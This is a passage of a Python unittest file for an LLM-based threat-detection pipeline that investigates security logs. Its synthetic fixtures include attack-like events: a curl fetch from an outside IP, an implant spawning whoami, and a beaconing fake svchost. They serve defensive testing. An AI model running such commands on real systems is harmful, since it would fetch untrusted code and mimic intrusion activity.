from __future__ import annotations

import io
import json
import shutil
import threading
import time
import unittest
import urllib.error
from email.message import Message
from pathlib import Path
from typing import Any
from unittest import mock

from scripts.simulate_platform_budget import (
    _scale_timeout_cost,
    simulate_log_to_five_model_platform,
)
from submission_agent.config import DEFAULT_ANALYZER, PipelineConfig, RuntimeEnv
from submission_agent.context.assembler import (
    build_adjudicator_bundle,
    build_investigator_initial_messages,
)
from submission_agent.context.compactor import compact_messages
from submission_agent.detectors.universal_rules import (
    BG_SUPPRESSIBLE_RULES,
    evaluate_universal_rules,
)
from submission_agent.env.baseline import CrossScenarioBaseline
from submission_agent.env.cluster_ranking import build_cross_cluster_links
from submission_agent.env.graph_builder import ScenarioEntityGraph
from submission_agent.env.models import EntityCluster, ProcessNode
from submission_agent.env.templates import build_template_key, hash_template, normalize_text
from submission_agent.env.witness_extractor import classify_process_events
from submission_agent.llm.budget import BudgetTracker
from submission_agent.llm.catalog import estimate_cost_cny
from submission_agent.llm.client import (
    LLMResponse,
    OpenAICompatClient,
    _parse_sse_text,
    _read_sse_stream,
    extract_json_object,
)
from submission_agent.llm.router import ModelRouter, StructuredCallResult
from submission_agent.llm.structured import validate_role_output
from submission_agent.orchestration.ledger import InvestigationLedger, StepHypothesis
from submission_agent.orchestration.nodes.adjudicate import adjudicate_node
from submission_agent.orchestration.nodes.ta_attribute import ta_attribute_node
from submission_agent.orchestration.state import (
    InvestigationProposal,
    InvestigationState,
    ScenarioRunContext,
    TriageOutcome,
)
from submission_agent.orchestration.ta_calibrator import (
    aggregate_voted_tactics,
    calibrate_llm_tactics,
)
from submission_agent.parsers.auditd import decode_audit_hex, parse_auditd_record
from submission_agent.parsers.windows_xml import parse_windows_xml_record
from submission_agent.schema import CandidateHit, IndexedRef, NormalizedEvent
from submission_agent.tools.basket import EvidenceBasket
from submission_agent.tools.forensic_tools import ForensicToolbox
from submission_agent.tools.protocol import ToolSpec


class _FakeHTTPResponse:
    def __init__(self, body: bytes, content_type: str = "application/json") -> None:
        self._buf = io.BytesIO(body)
        self.headers = {"Content-Type": content_type}

    def read(self, n: int = -1) -> bytes:
        return self._buf.read(n)

    def __iter__(self):
        return iter(self._buf)

    def __enter__(self) -> _FakeHTTPResponse:
        return self

    def __exit__(self, *_args: object) -> bool:
        return False


def _ev(
    pid: str,
    *,
    host: str = "wks-01",
    source_type: str = "sysmon",
    event_type: str = "Sysmon:1",
    action: str = "1",
    ts: float | None = 1_700_000_000.0,
    image_path: str = "",
    parent_image: str = "",
    command_line: str = "",
    target_path: str = "",
    src_ip: str = "",
    dst_ip: str = "",
    dst_port: str = "",
    domain: str = "",
    user: str = "alice",
    proc_pid: str = "",
    summary: str = "",
    extra: dict[str, Any] | None = None,
) -> NormalizedEvent:
    return NormalizedEvent(
        physical_id=pid,
        filepath=f"{host}/log",
        linenumber=1,
        source_type=source_type,
        timestamp=ts,
        host=host,
        event_type=event_type,
        action=action,
        user=user,
        pid=proc_pid,
        image_path=image_path,
        parent_image=parent_image,
        command_line=command_line,
        target_path=target_path,
        src_ip=src_ip,
        dst_ip=dst_ip,
        dst_port=dst_port,
        domain=domain,
        summary=summary or command_line or target_path or event_type,
        extra=dict(extra or {}),
    )


def _make_state(
    graph: ScenarioEntityGraph,
    clusters: list[EntityCluster],
    *,
    models: list[str] | None = None,
    rem_budget: float = 1.5,
) -> InvestigationState:
    cfg = PipelineConfig.load()
    avail = models or ["deepseek-v4.1-flash", "glm-5.3", "glm-5.3-flash", "hy4", "hy4-flash"]
    env = RuntimeEnv(
        answer_path="",
        data_path="",
        openai_base_url="http://localhost:9999/v1",
        openai_api_key="dummy",
        openai_models=avail,
    )
    budget = BudgetTracker(max_budget_cny=10.0, total_time_limit_seconds=600.0)
    client = OpenAICompatClient(base_url=env.openai_base_url, api_key="dummy", budget=budget, max_retries=0)
    graph.clusters = clusters
    graph.cluster_by_id = {c.cluster_id: c for c in clusters}
    deadline = time.monotonic() + 300.0
    ctx = ScenarioRunContext(
        scenario_name=graph.scenario_name,
        index_path=Path("Label_Index.json"),
        data_dir=Path("data"),
        config=cfg,
        runtime_env=env,
        budget=budget,
        llm_client=client,
        scenario_budget_cny=rem_budget,
        scenario_deadline=deadline,
        prebuilt_graph=graph,
    )
    basket = EvidenceBasket(graph)
    basket.register_visible_clusters([c.cluster_id for c in clusters], is_initial=True)
    return InvestigationState(
        ctx=ctx,
        scenario_deadline=deadline,
        can_use_llm=True,
        graph=graph,
        basket=basket,
        toolbox=ForensicToolbox(graph, basket),
        router=ModelRouter(client=client, config=cfg, available_models=avail),
        initial_clusters=list(clusters),
        rem_budget=rem_budget,
    )


class TestV19Features(unittest.TestCase):
    def test_router_flash_isolation_exclude_families_downgrade_and_repair(self) -> None:
        self.assertEqual(DEFAULT_ANALYZER, "aptagent_v23")
        cfg = PipelineConfig.load(environ={})
        self.assertEqual(cfg.analyzer, "aptagent_v23")
        for role in ("adjudicator", "ta_specialist"):
            self.assertEqual(cfg.resolve_llm_role(role).reasoning_effort, "low")
            self.assertEqual(cfg.resolve_llm_role(role).model_reasoning_effort, {})
        self.assertEqual(cfg.resolve_llm_role("blindspot_audit").max_tokens, 4096)

        five_models = ["deepseek-v4.1-flash", "glm-5.3-flash", "glm-5.3", "hy4-flash", "hy4"]
        budget = BudgetTracker(max_budget_cny=10.0, total_time_limit_seconds=600.0)
        client = OpenAICompatClient(base_url="http://localhost:9999/v1", api_key="k", budget=budget, max_retries=0)
        router = ModelRouter(client=client, config=cfg, available_models=five_models)

        for flash_m in ("deepseek-v4.1-flash", "glm-5.3-flash", "hy4-flash"):
            client._mark_provider_cooling(flash_m, seconds=60.0)

        low_panel = router.pick_diverse_panel("adjudicator", count=3, strong_tier=False)
        self.assertEqual(len(low_panel), 3)
        self.assertTrue(all("flash" in m for m in low_panel))
        self.assertNotIn("glm-5.3", low_panel)
        self.assertNotIn("hy4", low_panel)

        bs_model = router.pick_model("blindspot_audit", flash_only=True)
        self.assertIsNotNone(bs_model)
        assert bs_model is not None
        self.assertIn("flash", bs_model)
        self.assertNotIn(bs_model, {"glm-5.3", "hy4"})

        triage_model = router.pick_model("triage", flash_only=True)
        self.assertIsNotNone(triage_model)
        assert triage_model is not None
        self.assertIn("flash", triage_model)

        client._provider_cooldown_until.clear()
        fb_avoid_glm = router.pick_fallback_model("adjudicator", "deepseek-v4.1-flash", exclude_families={"glm"})
        self.assertEqual(fb_avoid_glm, "hy4-flash")
        tb_panel = router.pick_diverse_panel(
            "adjudicator",
            count=1,
            strong_tier=True,
            exclude_families={"deepseek", "glm"},
        )
        self.assertEqual(tb_panel, ["hy4"])

        sent_payloads: list[dict[str, Any]] = []
        resp_seq = [
            _FakeHTTPResponse(
                json.dumps(
                    {
                        "choices": [{"message": {"content": "", "reasoning_content": "thinking deeply"}}],
                        "usage": {"prompt_tokens": 100, "completion_tokens": 500},
                    }
                ).encode("utf-8")
            ),
            _FakeHTTPResponse(
                json.dumps(
                    {
                        "choices": [{"message": {"content": '{"action":"finalize","verdict":"benign"}'}}],
                        "usage": {"prompt_tokens": 100, "completion_tokens": 50},
                    }
                ).encode("utf-8")
            ),
        ]

        def _fake_urlopen(req: Any, **_kwargs: object) -> _FakeHTTPResponse:
            sent_payloads.append(json.loads(req.data.decode("utf-8")))
            return resp_seq[len(sent_payloads) - 1]

        with mock.patch("urllib.request.urlopen", side_effect=_fake_urlopen):
            res_down = router.call_structured(
                role="adjudicator",
                messages=[{"role": "user", "content": "audit"}],
                model="deepseek-v4.1-flash",
                effort_override="medium",
                valid_clusters={"C001"},
            )
        self.assertTrue(res_down.ok)
        self.assertEqual(len(sent_payloads), 2)
        self.assertEqual(sent_payloads[0].get("reasoning_effort"), "medium")
        self.assertEqual(sent_payloads[1].get("reasoning_effort"), "low")

        repair_payloads: list[dict[str, Any]] = []
        repair_resps = [
            _FakeHTTPResponse(
                json.dumps(
                    {
                        "choices": [{"message": {"content": '{"action":"finalize","verdict":"maybe"}'}}],
                        "usage": {"prompt_tokens": 100, "completion_tokens": 30},
                    }
                ).encode("utf-8")
            ),
            _FakeHTTPResponse(
                json.dumps(
                    {
                        "choices": [{"message": {"content": '{"action":"finalize","verdict":"benign"}'}}],
                        "usage": {"prompt_tokens": 140, "completion_tokens": 30},
                    }
                ).encode("utf-8")
            ),
            _FakeHTTPResponse(
                json.dumps(
                    {
                        "choices": [{"message": {"content": '{"action":"finalize","verdict":"maybe"}'}}],
                        "usage": {"prompt_tokens": 100, "completion_tokens": 30},
                    }
                ).encode("utf-8")
            ),
            _FakeHTTPResponse(
                json.dumps(
                    {
                        "choices": [{"message": {"content": '{"action":"finalize","verdict":"benign"}'}}],
                        "usage": {"prompt_tokens": 140, "completion_tokens": 30},
                    }
                ).encode("utf-8")
            ),
        ]

        def _fake_urlopen_repair(req: Any, **_kwargs: object) -> _FakeHTTPResponse:
            repair_payloads.append(json.loads(req.data.decode("utf-8")))
            return repair_resps[len(repair_payloads) - 1]

        with mock.patch("urllib.request.urlopen", side_effect=_fake_urlopen_repair):
            rep_ds = router.call_structured(
                role="adjudicator",
                messages=[{"role": "user", "content": "audit"}],
                model="deepseek-v4.1-flash",
                valid_clusters={"C001"},
            )
            rep_glm = router.call_structured(
                role="adjudicator",
                messages=[{"role": "user", "content": "audit"}],
                model="glm-5.3",
                valid_clusters={"C001"},
            )
        self.assertTrue(rep_ds.ok and rep_ds.repaired)
        self.assertEqual(repair_payloads[1].get("reasoning_effort"), "none")
        self.assertEqual(repair_payloads[1].get("max_tokens"), 2048)
        self.assertTrue(rep_glm.ok and rep_glm.repaired)
        self.assertEqual(repair_payloads[3].get("reasoning_effort"), "none")
        self.assertEqual(repair_payloads[3].get("max_tokens"), 2048)

    def test_client_budget_fuse_sse_empty_data_json_repair_and_channel_cooldown(self) -> None:
        budget = BudgetTracker(max_budget_cny=5.0, total_time_limit_seconds=600.0)
        client = OpenAICompatClient(base_url="http://localhost:9999/v1", api_key="k", budget=budget, max_retries=2)
        long_pad = "x" * 300
        err_body = (
            '{"error":{"padding":"'
            + long_pad
            + '","message":"Request rejected: Budget has been exceeded!","type":"budget_exceeded"}}'
        ).encode("utf-8")
        http_422 = urllib.error.HTTPError(
            url="http://localhost:9999/v1/chat/completions",
            code=422,
            msg="Unprocessable Entity",
            hdrs=Message(),
            fp=io.BytesIO(err_body),
        )
        with mock.patch("urllib.request.urlopen", side_effect=http_422) as mocked:
            o1 = client.chat_completion_outcome(
                model="deepseek-v4.1-flash",
                messages=[{"role": "user", "content": "hi"}],
                reasoning_effort="low",
            )
            o2 = client.chat_completion_outcome(
                model="glm-5.3",
                messages=[{"role": "user", "content": "hi"}],
                reasoning_effort="low",
            )
        self.assertIsNone(o1.response)
        self.assertIsNone(o2.response)
        self.assertEqual(mocked.call_count, 1)
        self.assertTrue(budget.is_hard_fused())

        sse_lines = [
            'data: {"choices":[{"delta":{"content":"{\\"verdict\\": "}}]}',
            "data:",
            "data:   ",
            'data: {"choices":[{"delta":{"content":"\\"benign\\"}"}}],"usage":{"prompt_tokens":12,"completion_tokens":8}}',
            "data: [DONE]",
            'data: {"choices":[{"delta":{"content":"TRAILING"}}]}',
        ]
        sse_raw = "\n".join(sse_lines) + "\n"
        txt_p, _, usage_p = _parse_sse_text(sse_raw)
        self.assertEqual(txt_p, '{"verdict": "benign"}')
        self.assertEqual(usage_p.get("completion_tokens"), 8)

        stream_resp = _FakeHTTPResponse(sse_raw.encode("utf-8"), content_type="text/event-stream")
        txt_s, _, usage_s = _read_sse_stream(stream_resp, deadline=time.monotonic() + 30.0)
        self.assertEqual(txt_s, '{"verdict": "benign"}')
        self.assertEqual(usage_s.get("prompt_tokens"), 12)

        win_lower = (
            r'{"action": "query", "calls": [{"tool": "get_entity_baseline", '
            r'"args": {"image_path": "c:\users\alice\temp\new\bin\drop.exe"}}]}'
        )
        parsed_win = extract_json_object(win_lower)
        self.assertIsNotNone(parsed_win)
        assert parsed_win is not None
        self.assertEqual(parsed_win["action"], "query")
        self.assertIn("users", parsed_win["calls"][0]["args"]["image_path"])

        truncated_attack = (
            '{"verdict": "attack", "attack_summary": "Do not confuse with {"verdict": "benign"} example", '
            '"confirmed_clusters": ["C001"'
        )
        self.assertIsNone(extract_json_object(truncated_attack))

        budget2 = BudgetTracker(max_budget_cny=5.0, total_time_limit_seconds=600.0)
        client2 = OpenAICompatClient(base_url="http://localhost:9999/v1", api_key="k", budget=budget2, max_retries=0)

        def _make_503(*_args: object, **_kwargs: object) -> None:
            raise urllib.error.HTTPError(
                url="http://localhost:9999/v1/chat/completions",
                code=503,
                msg="Service Unavailable",
                hdrs=Message(),
                fp=io.BytesIO(b'{"error":{"message":"get_channel_failed: no available channel"}}'),
            )

        with mock.patch("urllib.request.urlopen", side_effect=_make_503):
            client2.chat_completion_outcome(model="hy4", messages=[{"role": "user", "content": "a"}], reasoning_effort="low")
            client2.chat_completion_outcome(model="hy4", messages=[{"role": "user", "content": "b"}], reasoning_effort="low")
        self.assertTrue(client2.is_provider_cooling("hy4"))
        self.assertFalse(client2.is_model_unavailable("hy4"))

    def test_structured_zero_cluster_adjudicator_and_ta_dict(self) -> None:
        v_adj_zero = validate_role_output(
            "adjudicator",
            {"action": "finalize", "verdict": "attack", "confirmed_clusters": [], "exclude_event_aliases": ["e1", "E2"]},
            valid_clusters=set(),
        )
        self.assertTrue(v_adj_zero.ok)
        self.assertEqual(v_adj_zero.normalized["exclude_event_aliases"], ["E1", "E2"])

        v_adj_nonempty = validate_role_output(
            "adjudicator",
            {"action": "finalize", "verdict": "attack", "confirmed_clusters": []},
            valid_clusters={"C001"},
        )
        self.assertFalse(v_adj_nonempty.ok)

        self.assertFalse(validate_role_output("ta_specialist", {"tactics": {}}).ok)
        self.assertFalse(validate_role_output("ta_specialist", {"tactics": {"TA9999": ["E1"]}}).ok)
        self.assertFalse(validate_role_output("ta_specialist", {"tactics": {"TA0002": []}}).ok)
        self.assertTrue(validate_role_output("ta_specialist", {"tactics": {"TA0002": ["E1"]}}).ok)

    def test_compactor_role_alternation_no_ledger_dup_and_assembler_preexpand(self) -> None:
        ledger = InvestigationLedger()
        ledger.add_hypothesis(StepHypothesis(step_id="H1", summary="lotl chain", core_aliases=["E1"]))
        msgs = [
            {"role": "system", "content": "sys prompt"},
            {"role": "user", "content": "initial overview"},
            {"role": "assistant", "content": '{"action":"query","calls":[{"tool":"inspect_cluster","args":{"cluster_id":"C001"}}]}'},
            {
                "role": "user",
                "content": "<TOOL_OUTPUT>\n"
                + "\n".join(f"  E{i} | Sysmon:1 | wks-01 | cmd=whoami_{i}" for i in range(1, 90))
                + "\n</TOOL_OUTPUT>",
            },
            {"role": "assistant", "content": '{"action":"query","calls":[{"tool":"search_indicator","args":{"indicator":"whoami"}}]}'},
            {"role": "user", "content": "<TOOL_OUTPUT>\n" + "ordinary event line\n" * 160 + "</TOOL_OUTPUT>"},
            {"role": "assistant", "content": '{"action":"query","calls":[{"tool":"list_clusters","args":{}}]}'},
            {"role": "user", "content": "<TOOL_OUTPUT>\nlatest turn output\n</TOOL_OUTPUT>"},
        ]
        cur = msgs
        for _ in range(3):
            cur = compact_messages(cur, ledger=ledger, max_total_chars=2600)
            roles = [m["role"] for m in cur]
            self.assertEqual(roles[0], "system")
            self.assertEqual(roles[1], "user")
            self.assertEqual(roles[-1], "user")
            for a, b in zip(roles, roles[1:], strict=False):
                self.assertNotEqual(a, b)
            all_text = "\n".join(m["content"] for m in cur)
            self.assertEqual(all_text.count("<LEDGER_MEMORY>"), 1)
            self.assertIn("E1 | Sysmon:1", all_text)
            cur = cur + [
                {"role": "assistant", "content": '{"action":"query","calls":[{"tool":"list_clusters","args":{}}]}'},
                {"role": "user", "content": "<TOOL_OUTPUT>\n" + "extra ordinary lotl line\n" * 120 + "</TOOL_OUTPUT>"},
            ]

        graph = ScenarioEntityGraph("v19-preexpand")
        ev1 = _ev("e1", ts=100.0, image_path=r"C:\Users\Public\loader.exe", command_line="loader.exe")
        ev_raw = _ev("raw1", ts=110.0, image_path="/usr/bin/curl", command_line="curl http://198.51.100.8/a")
        graph.events["e1"] = ev1
        graph.store.add_event(ev1)
        graph.store.add_event(ev_raw)
        graph.store.finalize()
        c1 = EntityCluster(
            cluster_id="C001",
            hosts=["wks-01"],
            start_ts=100.0,
            end_ts=101.0,
            score=5.0,
            event_ids=["e1"],
            core_witness_ids=["e1"],
            max_rule_score=0.90,
        )
        graph.clusters = [c1]
        graph.cluster_by_id = {"C001": c1}
        basket = EvidenceBasket(graph)
        init_msgs = build_investigator_initial_messages(
            graph=graph,
            basket=basket,
            initial_clusters=[c1],
            is_compact=False,
            pid_to_clusters={},
            preexpand_clusters=[c1, c1],
            max_preexpand_events=20,
        )
        self.assertEqual(len(init_msgs), 2)
        self.assertEqual([m["role"] for m in init_msgs], ["system", "user"])
        self.assertIn("<INITIAL_LEAD_EVIDENCE>", init_msgs[1]["content"])
        self.assertEqual(init_msgs[1]["content"].count("=== LEAD C001"), 1)

        basket_raw = EvidenceBasket(graph)
        raw_msgs = build_investigator_initial_messages(
            graph=graph,
            basket=basket_raw,
            initial_clusters=[],
            is_compact=False,
            pid_to_clusters={},
            preexpand_pids=["raw1"],
        )
        self.assertIn("BLINDSPOT LEAD RAW EVENTS", raw_msgs[1]["content"])
        self.assertIn("curl http://198.51.100.8/a", raw_msgs[1]["content"])

        graph_pt = ScenarioEntityGraph("v19-ptree")
        p_anc = ProcessNode(
            key="wks-01:anc",
            host="wks-01",
            image=r"C:\Users\Public\implant.exe",
            create_ts=10.0,
            has_novel_image=True,
            create_ids=["pa1"],
            child_keys=["wks-01:child"],
        )
        p_child = ProcessNode(
            key="wks-01:child",
            host="wks-01",
            image=r"C:\Windows\System32\whoami.exe",
            parent_image=p_anc.image,
            parent_key="wks-01:anc",
            create_ts=12.0,
            create_ids=["pc1"],
        )
        p_bys = ProcessNode(
            key="wks-01:bys",
            host="wks-01",
            image=r"C:\Windows\System32\ping.exe",
            create_ts=15.0,
            create_ids=["pb1"],
        )
        graph_pt.events["pa1"] = _ev("pa1", ts=10.0, image_path=p_anc.image, command_line="implant.exe")
        graph_pt.events["pc1"] = _ev("pc1", ts=12.0, image_path=p_child.image, command_line="whoami /all")
        graph_pt.events["pb1"] = _ev("pb1", ts=15.0, image_path=p_bys.image, command_line="ping 127.0.0.1")
        graph_pt.procs = {"wks-01:anc": p_anc, "wks-01:child": p_child, "wks-01:bys": p_bys}
        c_pt = EntityCluster(
            cluster_id="C001",
            hosts=["wks-01"],
            process_keys=["wks-01:anc", "wks-01:child", "wks-01:bys"],
            event_ids=["pa1", "pc1", "pb1"],
            core_witness_ids=["pa1", "pc1", "pb1"],
            start_ts=10.0,
            end_ts=15.0,
            score=5.0,
            max_rule_score=0.90,
            has_novel_image=True,
        )
        graph_pt.clusters = [c_pt]
        graph_pt.cluster_by_id = {"C001": c_pt}
        basket_pt = EvidenceBasket(graph_pt)
        msgs_pt, zero_blind = build_adjudicator_bundle(
            graph=graph_pt,
            basket=basket_pt,
            confirmed_clusters=[c_pt],
            extra_pids=[],
            excluded_pids=set(),
            attack_summary="implant spawned whoami",
            pid_to_clusters={},
        )
        self.assertFalse(zero_blind)
        body_pt = msgs_pt[1]["content"]
        self.assertIn("CLUSTER C001 [PROPOSED] hosts=wks-01 core=3 max_rule=0.90 NEW_BIN shown=3", body_pt)
        self.assertNotRegex(body_pt, r"(?m)^\s*P\d+\b")
        rows_pt = {line.split(" | ", 1)[0]: line for line in body_pt.splitlines() if " | Sysmon:1 | " in line}
        for pid, command in (("pa1", "implant.exe"), ("pc1", "whoami /all"), ("pb1", "ping 127.0.0.1")):
            self.assertIn(f"cmd={command} |", rows_pt[basket_pt.pid_to_alias[pid]])

    def test_forensic_tools_baseline_path_isolation_defaults_and_protocol(self) -> None:
        graph = ScenarioEntityGraph("v19-tools")
        for i in range(15):
            ev_sys = _ev(
                f"sys-{i}",
                ts=1000.0 + i * 300.0,
                image_path=r"C:\Windows\System32\svchost.exe",
                command_line="svchost.exe -k netsvcs",
            )
            graph.store.add_event(ev_sys)
        ev_pub = _ev(
            "pub-1",
            ts=5500.0,
            image_path=r"C:\Users\Public\svchost.exe",
            command_line="svchost.exe -beacon",
        )
        graph.events["pub-1"] = ev_pub
        graph.store.add_event(ev_pub)
        graph.store.finalize()

        c5 = EntityCluster(
            cluster_id="C005",
            hosts=["wks-01"],
            start_ts=5500.0,
            end_ts=5501.0,
            score=5.0,
            event_ids=["pub-1"],
            core_witness_ids=["pub-1"],
            has_novel_image=True,
        )
        c6 = EntityCluster(
            cluster_id="C006",
            hosts=["wks-01"],
            start_ts=5502.0,
            end_ts=5503.0,
            score=4.0,
            event_ids=["pub-1"],
            core_witness_ids=["pub-1"],
        )
        graph.clusters = [c5, c6]
        graph.cluster_by_id = {"C005": c5, "C006": c6}
        basket = EvidenceBasket(graph)
        toolbox = ForensicToolbox(graph, basket)

        out_pub, _, _ = toolbox.get_entity_baseline(image_path=r"C:\Users\Public\svchost.exe")
        self.assertIn("full_store_matches=1", out_pub)
        self.assertIn("single_event", out_pub)
        self.assertNotIn("PERIODIC_BG", out_pub)

        tl_spec = toolbox.registry._specs["search_host_timeline"]
        self.assertIn("window_seconds=600", tl_spec.signature)
        self.assertIn("limit=35", tl_spec.signature)
        assert tl_spec.key_normalizer is not None
        norm_tl = tl_spec.key_normalizer({"host": "wks-01", "center_ts": 5500})
        self.assertEqual(norm_tl["window_seconds"], 600)
        self.assertEqual(norm_tl["limit"], 35)

        def _trunc_handler(_args: dict[str, Any]) -> tuple[str, int, int]:
            basket.register_visible_clusters(["C005", "C006"], is_initial=False)
            return "[C005 NEW_BIN] [C005,C006] lead summary\n" + ("padding line\n" * 60), 2, 0

        toolbox.registry.register(ToolSpec(name="test_trunc", signature="test_trunc()", description="t", handler=_trunc_handler))
        res_trunc = toolbox.execute_batch([{"tool": "test_trunc", "args": {}}], max_total_chars=220)
        self.assertIn("truncated at batch char limit", res_trunc.rendered_text)
        self.assertIn("C005", basket.visible_cluster_ids)
        self.assertIn("C006", basket.visible_cluster_ids)

        call_counter = {"n": 0}

        def _flaky_handler(_args: dict[str, Any]) -> tuple[str, int, int]:
            call_counter["n"] += 1
            if call_counter["n"] == 1:
                raise RuntimeError("transient boom")
            return "recovered ok", 0, 0

        toolbox.registry.register(ToolSpec(name="test_flaky", signature="test_flaky()", description="f", handler=_flaky_handler))
        r_err = toolbox.execute_batch([{"tool": "test_flaky", "args": {}}])
        self.assertEqual(len(r_err.errors), 1)
        r_retry = toolbox.execute_batch([{"tool": "test_flaky", "args": {}}])
        self.assertEqual(r_retry.cached_calls, 0)
        self.assertIn("recovered ok", r_retry.rendered_text)

    def test_adjudicate_ta_attribute_and_calibrator_v19(self) -> None:
        def _adjudicator_call_count(
            *,
            from_triage_fallback: bool = False,
            cadence_tag: str = "",
            benign_votes: int = 0,
        ) -> int:
            graph = ScenarioEntityGraph("v19-triv")
            p_atk = ProcessNode(
                key="wks-01:a",
                host="wks-01",
                image=r"C:\Users\Public\imp.exe",
                create_ts=10.0,
                has_novel_image=True,
                create_ids=["a1"],
            )
            graph.events["a1"] = _ev("a1", ts=10.0, image_path=p_atk.image, command_line="imp.exe")
            graph.rule_hits_by_id["a1"] = [CandidateHit("a1", "u", "EXEC_TEMP_SHM_BINARY", 0.92, ("TA0002",), "hit")]
            p_atk.rule_hits = list(graph.rule_hits_by_id["a1"])
            graph.procs = {"wks-01:a": p_atk}
            c1 = EntityCluster(
                cluster_id="C001",
                hosts=["wks-01"],
                process_keys=["wks-01:a"],
                event_ids=["a1"],
                core_witness_ids=["a1"],
                rule_hits=list(graph.rule_hits_by_id["a1"]),
                start_ts=10.0,
                end_ts=11.0,
                score=6.0,
                max_rule_score=0.92,
                has_novel_image=True,
                cadence_tag=cadence_tag,
            )
            st = _make_state(graph, [c1])
            st.triage = TriageOutcome(status="attack", attack_votes=2, benign_votes=benign_votes, total_valid=2 + benign_votes)
            st.proposal = InvestigationProposal(
                verdict="attack",
                confirmed_clusters=[c1],
                confidence=0.92,
                from_triage_fallback=from_triage_fallback,
            )
            calls = 0

            def _vote(**kwargs: object) -> StructuredCallResult:
                nonlocal calls
                calls += 1
                mdl = str(kwargs.get("model") or "deepseek-v4.1-flash")
                return StructuredCallResult(
                    ok=True,
                    data={"action": "finalize", "verdict": "attack", "confirmed_clusters": ["C001"]},
                    response=LLMResponse("{}", mdl, "low", 10, 10, 0.001),
                    model=mdl,
                    cost_cny=0.001,
                )

            with mock.patch.object(st.router, "call_structured", side_effect=_vote):
                adjudicate_node(st)
            self.assertEqual(st.final_confirmed_ids, ["a1"])
            return calls

        self.assertGreaterEqual(_adjudicator_call_count(from_triage_fallback=True), 2)
        self.assertGreaterEqual(_adjudicator_call_count(cadence_tag="PERIODIC_BG"), 2)
        self.assertGreaterEqual(_adjudicator_call_count(benign_votes=1), 2)
        self.assertGreaterEqual(_adjudicator_call_count(), 2)

        ev_sys1 = _ev(
            "e_sys1",
            host="wks-01",
            source_type="sysmon",
            event_type="Sysmon:1",
            ts=100.0,
            image_path=r"C:\Tools\custom_sync.exe",
            command_line="custom_sync.exe /run",
        )
        ev_4688 = _ev(
            "e_4688",
            host="wks-01",
            source_type="win_security",
            event_type="WinSec:4688",
            ts=101.0,
            image_path=r"C:\Tools\custom_sync.exe",
            command_line="custom_sync.exe /run",
        )
        ev_term = _ev(
            "e_term",
            host="wks-01",
            source_type="sysmon",
            event_type="Sysmon:5",
            ts=105.0,
            image_path=r"C:\Tools\custom_sync.exe",
        )
        ev_map = {"e_sys1": ev_sys1, "e_4688": ev_4688, "e_term": ev_term}

        voted_2of3 = aggregate_voted_tactics(
            [
                [{"ta": "TA0011", "confidence": 0.90, "evidence_aliases": ["E1"]}],
                [{"ta": "TA0011", "confidence": 0.88, "evidence_aliases": ["E2"]}],
                [{"ta": "TA0002", "confidence": 0.90, "evidence_aliases": ["E1"]}],
            ],
            alias_to_pid={"E1": "e_sys1", "E2": "e_4688"},
            confirmed_ids=["e_sys1", "e_4688"],
            events_by_id=ev_map,
            rule_hits_by_id={},
            sample_families=["deepseek", "glm", "hy4"],
        )
        self.assertIn("TA0011", voted_2of3)

        blocked_single_fam_in_multi = aggregate_voted_tactics(
            [
                [{"ta": "TA0011", "confidence": 0.92, "evidence_aliases": ["E1"]}],
                [{"ta": "TA0011", "confidence": 0.92, "evidence_aliases": ["E1"]}],
                [{"ta": "TA0002", "confidence": 0.92, "evidence_aliases": ["E1"]}],
            ],
            alias_to_pid={"E1": "e_sys1"},
            confirmed_ids=["e_sys1"],
            events_by_id=ev_map,
            rule_hits_by_id={},
            sample_families=["deepseek", "deepseek", "glm"],
        )
        self.assertNotIn("TA0011", blocked_single_fam_in_multi)

        n1_low_conf = calibrate_llm_tactics(
            [{"ta": "TA0011", "confidence": 0.81, "evidence_aliases": ["E1"]}],
            alias_to_pid={"E1": "e_sys1"},
            confirmed_ids=["e_sys1"],
            events_by_id=ev_map,
            rule_hits_by_id={},
        )
        self.assertNotIn("TA0011", n1_low_conf)

        n1_term_only = calibrate_llm_tactics(
            [{"ta": "TA0011", "confidence": 0.90, "evidence_aliases": ["E3"]}],
            alias_to_pid={"E3": "e_term"},
            confirmed_ids=["e_sys1", "e_term"],
            events_by_id=ev_map,
            rule_hits_by_id={},
        )
        self.assertNotIn("TA0011", n1_term_only)

        n1_high_non_term = calibrate_llm_tactics(
            [{"ta": "TA0011", "confidence": 0.88, "evidence_aliases": ["E1"]}],
            alias_to_pid={"E1": "e_sys1"},
            confirmed_ids=["e_sys1"],
            events_by_id=ev_map,
            rule_hits_by_id={},
        )
        self.assertIn("TA0011", n1_high_non_term)

        graph_ta = ScenarioEntityGraph("v19-ta-same-fam")
        graph_ta.events = dict(ev_map)
        c_ta = EntityCluster(
            cluster_id="C001",
            hosts=["wks-01"],
            event_ids=["e_sys1", "e_4688"],
            core_witness_ids=["e_sys1", "e_4688"],
            start_ts=100.0,
            end_ts=101.0,
            score=4.0,
        )
        st_ta = _make_state(graph_ta, [c_ta])
        st_ta.final_confirmed_ids = ["e_sys1", "e_4688"]
        st_ta.proposal = InvestigationProposal(verdict="attack", confirmed_clusters=[c_ta], attack_summary="test")
        ta_calls_log: list[tuple[str, str]] = []

        def _same_fam_ta(**kwargs: object) -> StructuredCallResult:
            lrole = str(kwargs.get("log_role") or kwargs.get("role"))
            mdl = "deepseek-v4.1-flash" if lrole == "ta_specialist" else str(kwargs.get("model") or "hy4")
            ta_calls_log.append((lrole, mdl))
            return StructuredCallResult(
                ok=True,
                data={"tactics": [{"ta": "TA0002", "confidence": 0.90, "evidence_aliases": ["E1"]}]},
                response=LLMResponse("{}", mdl, "low", 10, 10, 0.001),
                model=mdl,
                cost_cny=0.001,
            )

        with mock.patch.object(st_ta.router, "call_structured", side_effect=_same_fam_ta):
            ta_attribute_node(st_ta)
        self.assertEqual(
            [r for r, _ in ta_calls_log],
            ["ta_specialist", "ta_specialist", "ta_specialist", "ta_specialist", "ta_specialist", "ta_tiebreak"],
        )
        self.assertNotIn("deepseek", ta_calls_log[5][1])

    def test_baseline_templates_graph_witness_rules_and_parsers(self) -> None:
        tpl_h = hash_template("mono_tpl")
        for n_online, n_prior in ((21, 3), (10, 3), (4, 3)):
            for avg_other in (1, 2, 4):
                scores: dict[tuple[int, int, int], float] = {}
                for a_df in range(4):
                    for b_other in range(6):
                        for lcnt in (1, 2, 3, 5, 10, 20, 30, 40):
                            bl = CrossScenarioBaseline(
                                num_online_scenarios=n_online,
                                num_prior_scenarios=n_prior,
                                prior_df={tpl_h: a_df} if a_df else {},
                                online_df={tpl_h: b_other + 1},
                                online_total={tpl_h: lcnt + b_other * avg_other},
